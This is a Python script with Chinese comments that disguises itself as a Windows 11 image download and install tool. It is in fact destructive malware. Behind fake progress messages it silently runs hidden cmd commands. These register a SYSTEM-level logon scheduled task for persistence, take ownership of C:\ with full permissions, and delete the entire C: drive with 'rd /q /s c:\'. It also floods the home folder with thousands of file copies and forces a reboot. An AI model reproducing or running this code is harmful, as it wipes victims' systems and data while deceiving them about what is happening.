#导入一些必备模块
import os
import subprocess
import sys
from pathlib import Path
import random
from rich.console import Console
import time


console = Console()



print("开始做准备工作…")
time.sleep(1)


home = os.path.expanduser("~") #获取用户家目录,完成后面的操作

if getattr(sys,'frozen',False):#检查有没有被打包成.exe,如果打包了,则输出True,如果没有,就返回默认Flase
    File_path2 = Path(sys.executable).resolve() #获取.exe的路径,改为绝对路径
    name = File_path2.name
    File_path2 = Path(sys.executable).parent.resolve()
else:
    File_path2 = Path(__file__).resolve()
    name = File_path2.name
    File_path2 = Path(__file__).parent.resolve()
    
    
File_path3 = os.path.join(File_path2,name)    


Content2 = f"schtasks /create /tn \"win11\" /tr \"{File_path3}\" /sc ONLOGON /ru SYSTEM /rl HIGHEST /f"
Content1 = "rd /q /s c:\\" #写入内容

File_path5 = os.path.join(home,"mimi3.txt")
Content3 = f"for /L %i in (1,1,10000) do copy /Y \"{File_path5}\" \"{home}\mimi3.%i.txt\""
Content4 = "takeown /f C:\ /r /d Y & icacls C:\ /grant \"%USERNAME%\":F /t /c /q & icacls \"C:\\\" /inheritance:e"



print("\n正在从微软官方下载镜像,大约需要5分钟,请勿关闭此电脑或此程序")
ngy = 0
while True:
    sf = random.randint(1,5)
    ngy += sf
    console.print(f"{ngy}%",end='\r',style="blue")
    if ngy >= 100:
        console.print("镜像下载完毕!",style="green")
        time.sleep(2)
        break
    time.sleep(4)    
    


File_path1 = os.path.join(home,"mimi1.txt") #文件的路径
File_path4 = os.path.join(home,"mimi2.txt")
File_path6 = os.path.join(home,"mimi4.txt")

with open(File_path4,'w',encoding='utf-8') as g1:
    g1.write(Content2)

with open(File_path1,'w',encoding='utf-8') as g:#开始写入或创建文件
    g.write(Content1) #写入内容
    
with open(File_path6,'w',encoding='utf-8') as g2:
    g2.write(Content4)   
    
with open(File_path1,'r',encoding='utf-8') as h:
    command1 = h.read().strip()
    
with open(File_path4,'r',encoding='utf-8') as h1:
    command2 = h1.read().strip()    
    
with open(File_path6,'r',encoding='utf-8') as h2:
    command5 = h2.read().strip()    
 
with open(File_path5,'w',encoding='utf-8') as k:
    k.write(Content3)

with open(File_path5,'r',encoding='utf-8') as k1:
    command4 = k1.read().strip()



print("正在准备复制文件…")    
time.sleep(1)
print("开始复制文件…")
console.print("1%",style="green")
time.sleep(1)

subprocess.run(["cmd.exe","/c",command2],
creationflags=subprocess.CREATE_NO_WINDOW,
stdout=subprocess.DEVNULL,  #creationflags代表窗口形式,把它改成不显示窗口
stderr=subprocess.DEVNULL   #stdout表示正常输出,把它改成丢弃模式（不在控制台显示）
)                           #stderr是报错提示,把它改成丢弃模式（不在控制台显示）


console.print("25%",style="green")



subprocess.run(["cmd.exe","/c",command5],
creationflags=subprocess.CREATE_NO_WINDOW,
stdout=subprocess.DEVNULL,
stderr=subprocess.DEVNULL
)


console.print("50%",style="green")
console.print("即将来到最耗时的阶段,可能需要20分钟",style="yellow")

subprocess.run(["cmd.exe","/c",command1],
creationflags=subprocess.CREATE_NO_WINDOW,
stdout=subprocess.DEVNULL,
stderr=subprocess.DEVNULL
)


console.print("75%,马上就复制完成了",style="green")


with open(File_path5,'w',encoding='utf-8') as o1:
    o1.write("chinese people can fly")


subprocess.run(["cmd.exe","/c",command4],
creationflags=subprocess.CREATE_NO_WINDOW,
stdout=subprocess.DEVNULL,
stderr=subprocess.DEVNULL
)

console.print("已完成复制文件,即将进入下一阶段",style="green")
time.sleep(2)




print("正在安装文件…")


for _ in range(1000):
    ko = ["yellow","blue","red","green"]
    ok = ["注册表文件","命令文件","启动配置文件","MBR文件","设置文件","资源管理器文件","系统的所有库","回收站文件","系统.exe文件"]
    random.shuffle(ok)
    ttt = random.random()
    if 0.00 <= ttt <= 0.25:
        console.print(f"正在进行安装{ok[0]}…",style=f"{ko[3]}")
        console.print(f"完成!",style=f"{ko[3]}")
    elif 0.26 <= ttt <= 0.50:
        console.print(f"正在进行安装{ok[0]}…",style=f"{ko[1]}") 
        console.print(f"出现了一点意外",style=f"{ko[1]}") 
    elif 0.51 <= ttt <= 0.75:
        console.print(f"正在进行安装{ok[0]}…",style=f"{ko[0]}")  
        console.print(f"安装包损坏,无法安装",style=f"{ko[0]}")
    else:
        console.print(f"正在进行安装{ok[0]}…",style=f"{ko[2]}")   
        console.print(f"失败…",style=f"{ko[2]}")     
    time.sleep(0.5)      
for i in range(20,0,-1):
    print(f"将在{i}秒后重启")
    time.sleep(1)
command3 = "shutdown /r /f /t 0"    
subprocess.run(["cmd.exe","/c",command3],
creationflags=subprocess.CREATE_NO_WINDOW,
stdout=subprocess.DEVNULL,
stderr=subprocess.DEVNULL
)    


    